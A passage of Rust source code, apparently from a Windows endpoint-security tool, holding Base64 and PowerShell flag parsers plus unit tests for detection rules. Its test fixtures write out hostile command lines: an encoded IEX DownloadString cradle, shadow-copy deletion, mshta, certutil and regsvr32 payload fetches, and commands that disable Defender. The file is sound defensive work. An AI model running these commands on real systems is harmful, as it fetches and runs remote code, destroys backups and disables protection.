                if !is_last {
                    return None;
                }
                out.push((a << 2) | (b >> 4));
            }
            (c_byte, b'=') => {
                if !is_last {
                    return None;
                }
                let c = decode_b64_char(c_byte)?;
                out.push((a << 2) | (b >> 4));
                out.push((b << 4) | (c >> 2));
            }
            (b'=', _) => return None,
            (c_byte, d_byte) => {
                let c = decode_b64_char(c_byte)?;
                let d = decode_b64_char(d_byte)?;
                out.push((a << 2) | (b >> 4));
                out.push((b << 4) | (c >> 2));
                out.push((c << 6) | d);
            }
        }
    }

    Some(out)
}

fn decode_b64_char(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' | b'-' => Some(62),
        b'/' | b'_' => Some(63),
        _ => None,
    }
}

/// Checks if `haystack` (already lowercased) contains `needle` bounded by
/// non-identifier characters on both sides.
fn contains_word(haystack: &str, needle: &str) -> bool {
    if needle.is_empty() || haystack.len() < needle.len() {
        return false;
    }
    let bytes = haystack.as_bytes();
    let mut start = 0usize;
    while let Some(rel) = haystack[start..].find(needle) {
        let pos = start + rel;
        let end = pos + needle.len();
        let left_ok = pos == 0 || !is_word_byte(bytes[pos - 1]);
        let right_ok = end == bytes.len() || !is_word_byte(bytes[end]);
        if left_ok && right_ok {
            return true;
        }
        start = pos + 1;
    }
    false
}

fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

/// Checks if `haystack` (lowercased) contains `-<flag>` or `/<flag>` as a
/// standalone switch token.
fn has_flag_token(haystack: &str, flag: &str) -> bool {
    for prefix in ['-', '/'] {
        let pattern = format!("{prefix}{flag}");
        let bytes = haystack.as_bytes();
        let mut start = 0usize;
        while let Some(rel) = haystack[start..].find(&pattern) {
            let pos = start + rel;
            let end = pos + pattern.len();
            let left_ok = pos == 0 || !is_word_byte(bytes[pos - 1]);
            let right_ok = end == bytes.len()
                || !is_word_byte(bytes[end])
                || bytes[end] == b':'
                || bytes[end] == b'=';
            if left_ok && right_ok {
                return true;
            }
            start = pos + 1;
        }
    }
    false
}

/// Checks for `-<flag>` where the immediately following argument is NOT `$false` or `0`.
fn has_flag_not_false(haystack: &str, flag: &str) -> bool {
    let tokens = tokenize_command_line(haystack);
    for (idx, tok) in tokens.iter().enumerate() {
        let Some(rest) = strip_flag_prefix(tok) else {
            continue;
        };
        let (name, inline_val) = match rest.find([':', '=']) {
            Some(pos) => (&rest[..pos], Some(&rest[pos + 1..])),
            None => (rest, None),
        };
        if name != flag {
            continue;
        }
        let val = inline_val
            .filter(|v| !v.is_empty())
            .or_else(|| tokens.get(idx + 1).map(String::as_str))
            .unwrap_or_default()
            .trim();
        if val == "$false" || val == "false" || val == "0" {
            continue;
        }
        return true;
    }
    false
}

/// Checks for PowerShell hidden window flags (`-w hidden`, `-win hidden`,
/// `-windowstyle hidden`, `-w 1`, `/windowstyle hidden`, etc.).
fn has_hidden_window_flag(haystack_lower: &str) -> bool {
    if haystack_lower.is_empty() {
        return false;
    }
    let tokens = tokenize_command_line(haystack_lower);
    for (idx, tok) in tokens.iter().enumerate() {
        let Some(rest) = strip_flag_prefix(tok) else {
            continue;
        };
        let (name, inline_val) = match rest.find([':', '=']) {
            Some(pos) => (&rest[..pos], Some(&rest[pos + 1..])),
            None => (rest, None),
        };
        if !matches!(name, "w" | "wi" | "win" | "wind" | "window" | "windowstyle") {
            continue;
        }
        let val = inline_val
            .filter(|v| !v.is_empty())
            .or_else(|| tokens.get(idx + 1).map(String::as_str))
            .unwrap_or_default()
            .trim();
        if matches!(val, "hidden" | "hid" | "h" | "1") {
            return true;
        }
    }
    false
}

/// Checks for PowerShell execution policy bypass flags (`-ep bypass`,
/// `-exec bypass`, `-executionpolicy bypass` / `unrestricted`).
fn has_bypass_policy_flag(haystack_lower: &str) -> bool {
    if haystack_lower.is_empty() {
        return false;
    }
    let tokens = tokenize_command_line(haystack_lower);
    for (idx, tok) in tokens.iter().enumerate() {
        let Some(rest) = strip_flag_prefix(tok) else {
            continue;
        };
        let (name, inline_val) = match rest.find([':', '=']) {
            Some(pos) => (&rest[..pos], Some(&rest[pos + 1..])),
            None => (rest, None),
        };
        if !(name == "ep" || (name.len() >= 2 && "executionpolicy".starts_with(name))) {
            continue;
        }
        let val = inline_val
            .filter(|v| !v.is_empty())
            .or_else(|| tokens.get(idx + 1).map(String::as_str))
            .unwrap_or_default()
            .trim();
        if matches!(val, "bypass" | "unrestricted") {
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    fn encode_utf16le_base64(text: &str) -> String {
        const TABLE: &[u8; 64] =
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut bytes = Vec::with_capacity(text.len() * 2);
        for unit in text.encode_utf16() {
            bytes.extend_from_slice(&unit.to_le_bytes());
        }
        let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
        for chunk in bytes.chunks(3) {
            let b0 = chunk[0];
            let b1 = *chunk.get(1).unwrap_or(&0);
            let b2 = *chunk.get(2).unwrap_or(&0);
            out.push(TABLE[(b0 >> 2) as usize] as char);
            out.push(TABLE[(((b0 & 0x03) << 4) | (b1 >> 4)) as usize] as char);
            if chunk.len() > 1 {
                out.push(TABLE[(((b1 & 0x0F) << 2) | (b2 >> 6)) as usize] as char);
            } else {
                out.push('=');
            }
            if chunk.len() > 2 {
                out.push(TABLE[(b2 & 0x3F) as usize] as char);
            } else {
                out.push('=');
            }
        }
        out
    }

    fn spawn_event(parent: &str, image: &str, cmdline: &str) -> ProcessSpawnEvent {
        ProcessSpawnEvent {
            pid: 4242,
            ppid: 1000,
            parent_name: parent.to_string(),
            image_path: image.to_string(),
            command_line: cmdline.to_string(),
            user: r"WORKSTATION\developer".to_string(),
        }
    }

    #[test]
    fn base64_utf16le_round_trip_and_edge_cases() {
        let script = "IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/test')";
        let b64 = encode_utf16le_base64(script);
        assert_eq!(decode_utf16le_base64(&b64).as_deref(), Some(script));

        // Malformed / invalid Base64 must gracefully return None, never panic.
        assert_eq!(decode_utf16le_base64(""), None);
        assert_eq!(decode_utf16le_base64("!!!not-base64!!!"), None);
        assert_eq!(decode_utf16le_base64("A"), None);
        // Odd byte count (1 byte = "QQ==").
        assert_eq!(decode_utf16le_base64("QQ=="), None);
        // Odd byte count (3 bytes = "QUJD").
        assert_eq!(decode_utf16le_base64("QUJD"), None);
        // Over 64 KiB cap must return None gracefully.
        let oversized = "A".repeat(MAX_ENCODED_COMMAND_B64_BYTES + 4);
        assert_eq!(decode_utf16le_base64(&oversized), None);
    }

    #[test]
    fn encoded_command_flag_variants_are_decoded() {
        let script = "Get-Process";
        let b64 = encode_utf16le_base64(script);
        for flag in [
            "-e",
            "-ec",
            "-en",
            "-enc",
            "-ENC",
            "-encoded",
            "-EncodedCommand",
            "/enc",
            "/EncodedCommand",
        ] {
            let cmd = format!("powershell.exe -NoP {flag} {b64}");
            let decoded = decode_powershell_encoded_command("powershell.exe", &cmd)
                .unwrap_or_else(|| panic!("expected decode for {flag}"));
            assert_eq!(decoded.decoded_text, script);
        }

        // Inline colon syntax `-Enc:<B64>` and pwsh.exe
        let inline_cmd = format!("pwsh.exe -Enc:{b64}");
        let decoded = decode_powershell_encoded_command("pwsh.exe", &inline_cmd)
            .expect("inline colon syntax must decode");
        assert_eq!(decoded.decoded_text, script);
    }

    #[test]
    fn acceptance_bhv_002_powershell_encoded_iex_cradle() {
        let payload = "IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/test')";
        let b64 = encode_utf16le_base64(payload);
        let ev = spawn_event(
            "explorer.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            &format!("powershell.exe -NoP -W Hidden -Enc {b64}"),
        );

        let eval = evaluate_process_spawn(&ev);
        assert_eq!(
            eval.decoded_command
                .as_ref()
                .map(|d| d.decoded_text.as_str()),
            Some(payload)
        );
        let hit = eval.primary_match().expect("must hit BHV-002");
        assert_eq!(hit.rule_id, RULE_BHV_002);
        assert_eq!(hit.severity, ThreatSeverity::Critical);
        assert!(hit
            .decoded_command_preview
            .as_deref()
            .is_some_and(|p| p.contains("DownloadString")));
        assert!(matches!(
            eval.to_scan_verdict(),
            ScanVerdict::Malicious {
                severity: ThreatSeverity::Critical,
                source: DetectionSource::BehavioralEtw,
                ..
            }
        ));
    }

    #[test]
    fn bhv_001_shadow_copy_and_recovery_tampering() {
        let cases = [
            (
                r"C:\Windows\System32\vssadmin.exe",
                "vssadmin.exe delete shadows /all /quiet",
            ),
            (
                r"C:\Windows\System32\wbem\WMIC.exe",
                "wmic shadowcopy delete /nointeractive",
            ),
            (
                r"C:\Windows\System32\bcdedit.exe",
                "bcdedit /set {default} recoveryenabled no",
            ),
            (
                r"C:\Windows\System32\cmd.exe",
                "cmd.exe /c vssadmin delete shadows /for=c: /oldest",
            ),
        ];
        for (img, cmd) in cases {
            let eval = evaluate_process_spawn(&spawn_event("cmd.exe", img, cmd));
            let hit = eval
                .primary_match()
                .unwrap_or_else(|| panic!("expected BHV-001 for: {cmd}"));
            assert_eq!(hit.rule_id, RULE_BHV_001, "cmd={cmd}");
            assert_eq!(hit.severity, ThreatSeverity::Critical, "cmd={cmd}");
        }
    }

    #[test]
    fn bhv_003_lolbins_remote_payload_loading() {
        let cases = [
            (
                r"C:\Windows\System32\mshta.exe",
                "mshta.exe http://127.0.0.1:8080/stage.hta",
            ),
            (
                r"C:\Windows\System32\certutil.exe",
                "certutil.exe -urlcache -split -f https://example.invalid/drop.bin C:\\Temp\\a.bin",
            ),
            (
                r"C:\Windows\System32\regsvr32.exe",
                "regsvr32 /s /n /u /i:http://127.0.0.1/file.sct scrobj.dll",
            ),
            (
                r"C:\Windows\System32\rundll32.exe",
                "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)",
            ),
        ];
        for (img, cmd) in cases {
            let eval = evaluate_process_spawn(&spawn_event("explorer.exe", img, cmd));
            let hit = eval
                .primary_match()
                .unwrap_or_else(|| panic!("expected BHV-003 for: {cmd}"));
            assert_eq!(hit.rule_id, RULE_BHV_003, "cmd={cmd}");
            assert_eq!(hit.severity, ThreatSeverity::Critical, "cmd={cmd}");
        }
    }

    #[test]
    fn bhv_004_office_and_pdf_abnormal_child_chain() {
        let cases = [
            (
                "WINWORD.EXE",
                r"C:\Windows\System32\cmd.exe",
                "cmd.exe /c whoami",
            ),
            (
                "EXCEL.EXE",
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -Command dir",
            ),
            (
                "POWERPNT.EXE",
                r"C:\Windows\System32\wscript.exe",
                "wscript.exe x.vbs",
            ),
            (
                "AcroRd32.exe",
                r"C:\Windows\System32\mshta.exe",
                "mshta.exe local.hta",
            ),
            (
                "WINWORD.EXE",
                r"C:\Program Files\PowerShell\7\pwsh.exe",
                "pwsh.exe",
            ),
            (
                "EXCEL.EXE",
                r"C:\Windows\System32\rundll32.exe",
                "rundll32.exe payload.dll,Run",
            ),
        ];
        for (parent, img, cmd) in cases {
            let eval = evaluate_process_spawn(&spawn_event(parent, img, cmd));
            assert!(
                eval.matches.iter().any(|m| m.rule_id == RULE_BHV_004),
                "expected BHV-004 for {parent} -> {img}"
            );
            assert_eq!(eval.max_severity(), Some(ThreatSeverity::Critical));
        }
    }

    #[test]
    fn bhv_005_defender_exclusion_and_disable_tampering() {
        let cases = [
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                r"powershell.exe -Command Add-MpPreference -ExclusionPath C:\Users\Public",
            ),
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -Command Set-MpPreference -DisableRealtimeMonitoring $true",
            ),
            (
                r"C:\Program Files\PowerShell\7\pwsh.exe",
                &format!(
                    "pwsh.exe -W Hidden -Enc {}",
                    encode_utf16le_base64("Set-MpPreference -DisableRealtimeMonitoring $true")
                ),
            ),
        ];
        for (img, cmd) in cases {
            let eval = evaluate_process_spawn(&spawn_event("cmd.exe", img, cmd));
            assert!(
                eval.matches.iter().any(|m| m.rule_id == RULE_BHV_005),
                "expected BHV-005 for: {cmd}"
            );
        }

        // Re-enabling Defender (`$false`) must NOT false-positive.
        let reenabling = spawn_event(
            "WindowsTerminal.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -Command Set-MpPreference -DisableRealtimeMonitoring $false",
        );
        assert!(evaluate_process_spawn(&reenabling).is_clean());
    }

    #[test]
    fn developer_benign_commands_zero_false_positives() {
        let benign_cases: [(&str, &str, &str); 24] = [
            ("WindowsTerminal.exe", r"C:\Users\dev\.cargo\bin\cargo.exe", "cargo build --release --workspace"),
            ("WindowsTerminal.exe", r"C:\Users\dev\.cargo\bin\cargo.exe", "cargo test --workspace -- bhv_001_vssadmin_delete_shadows"),
            ("cargo.exe", r"C:\Users\dev\.rustup\toolchains\stable\bin\rustc.exe", "rustc --crate-name s8guard_core src/lib.rs -O"),
            ("WindowsTerminal.exe", r"C:\Program Files\Git\cmd\git.exe", "git status -sb"),
            ("WindowsTerminal.exe", r"C:\Program Files\Git\cmd\git.exe", "git commit -m \"feat: add vssadmin delete shadows rule\""),
            ("WindowsTerminal.exe", r"C:\Program Files\nodejs\node.exe", "node -e \"console.log('hello world')\""),
            ("WindowsTerminal.exe", r"C:\Program Files\nodejs\npm.exe", "npm install --no-audit"),
            ("WindowsTerminal.exe", r"C:\Program Files\nodejs\npm.exe", "npm run build"),
            ("Code.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -NoLogo -Command Get-ChildItem -Path C:\\Projects"),
            ("WindowsTerminal.exe", r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh.exe -NoProfile -Command Get-Process | Sort-Object CPU -Descending | Select-Object -First 10"),
            ("explorer.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -ExecutionPolicy Bypass -File C:\\Projects\\scripts\\build.ps1"),
            ("WindowsTerminal.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -Command Invoke-WebRequest -Uri https://api.github.com/zen"),
            ("Code.exe", r"C:\Windows\System32\cmd.exe", "cmd.exe /c dir /b C:\\Users\\dev\\workspace"),
            ("devenv.exe", r"C:\Program Files\Microsoft Visual Studio\2022\MSBuild\Current\Bin\MSBuild.exe", "MSBuild.exe Studio0808.sln /p:Configuration=Release"),
            ("MSBuild.exe", r"C:\Program Files\Microsoft Visual Studio\2022\VC\Tools\MSVC\bin\cl.exe", "cl.exe /O2 /W4 main.cpp"),
            ("explorer.exe", r"C:\Users\dev\AppData\Local\Programs\Microsoft VS Code\Code.exe", "Code.exe D:\\Antigravity\\Studio0808_Guard"),
            ("WindowsTerminal.exe", r"C:\Windows\System32\certutil.exe", "certutil.exe -hashfile C:\\Downloads\\installer.exe SHA256"),
            ("WindowsTerminal.exe", r"C:\Windows\System32\regsvr32.exe", "regsvr32.exe /s C:\\Program Files\\MyApp\\shell_ext.dll"),
            ("WindowsTerminal.exe", r"C:\Windows\System32\vssadmin.exe", "vssadmin.exe list shadows"),
            ("WindowsTerminal.exe", r"C:\Windows\System32\bcdedit.exe", "bcdedit.exe /enum"),
            ("WindowsTerminal.exe", r"C:\Windows\System32\wbem\WMIC.exe", "wmic os get Caption,Version"),
            ("WINWORD.EXE", r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "msedge.exe https://docs.microsoft.com"),
            ("WindowsTerminal.exe", r"C:\Windows\System32\findstr.exe", "findstr /s /i \"DownloadString\" src\\*.rs"),
            ("Code.exe", r"C:\Users\dev\.cargo\bin\rust-analyzer.exe", "rust-analyzer --log-file C:\\Temp\\ra.log"),
        ];

        for (parent, img, cmd) in benign_cases {
            let ev = spawn_event(parent, img, cmd);
            let eval = evaluate_process_spawn(&ev);
            assert!(
                eval.is_clean(),
                "false positive on benign developer command `{cmd}` (image={img}, parent={parent}): {:?}",
                eval.matches
            );
            assert_eq!(evaluate_to_scan_verdict(&ev), ScanVerdict::Clean);
        }
    }

    #[test]
    fn alert_summary_is_bounded_and_utf8_safe() {
        let long_script = format!(
            "IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/{}')",
            "安全測試".repeat(1200)
        );
        let b64 = encode_utf16le_base64(&long_script);
        let ev = spawn_event(
            "explorer.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            &format!("powershell.exe -NoP -W Hidden -Enc {b64}"),
        );
        let eval = evaluate_process_spawn(&ev);
        let summary = format_alert_summary("ALERT_ONLY", &ev, &eval, MAX_ALERT_SUMMARY_BYTES);
        assert!(summary.len() <= MAX_ALERT_SUMMARY_BYTES);
        assert!(summary.contains(RULE_BHV_002));
        assert!(summary.contains("decoded="));
    }
}
